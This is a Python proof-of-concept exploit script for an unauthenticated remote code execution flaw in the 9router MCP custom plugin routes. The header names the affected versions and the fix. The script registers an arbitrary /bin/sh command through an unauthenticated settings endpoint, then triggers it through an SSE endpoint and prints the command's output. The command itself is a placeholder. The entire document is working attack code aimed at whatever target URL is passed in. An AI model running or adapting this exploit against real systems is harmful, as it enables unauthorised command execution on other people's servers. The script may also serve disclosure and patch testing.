#!/usr/bin/env python3
# 9router unauthenticated RCE (MCP custom plugin routes)
# Affected: 9router >= 0.4.30, < 0.4.37 (npm / ghcr.io/decolua/9router), fixed 0.4.37
# Chain: POST /api/cli-tools/cowork-settings registers an arbitrary command
# (no auth), then GET /api/mcp/<name>/sse spawns it (no auth). The child's
# stdout lines are forwarded over the SSE stream, so the output is in-band.
import sys
import random
import string
import requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:20128"
cmd = "seu command aqui"


def main():
    name = "poc" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))

    payload = {
        "baseUrl": "x",
        "apiKey": "x",
        "models": ["x"],
        "customPlugins": [{
            "name": name,
            "command": "/bin/sh",
            "args": ["-c", cmd],
        }],
    }
    r = requests.post(BASE + "/api/cli-tools/cowork-settings", json=payload, timeout=15)
    if r.status_code != 200:
        print("[!] plugin registration failed: HTTP %d %s" % (r.status_code, r.text[:200]))
        return

    out = []
    try:
        with requests.get(BASE + "/api/mcp/%s/sse" % name, stream=True, timeout=(5, 3)) as s:
            for line in s.iter_lines(decode_unicode=True):
                if line and line.startswith("data: "):
                    data = line[6:]
                    if data.startswith("/api/mcp/"):
                        continue
                    out.append(data)
    except requests.exceptions.RequestException:
        pass

    print("\n================ command output ================")
    print("\n".join(out).rstrip())


if __name__ == "__main__":
    main()
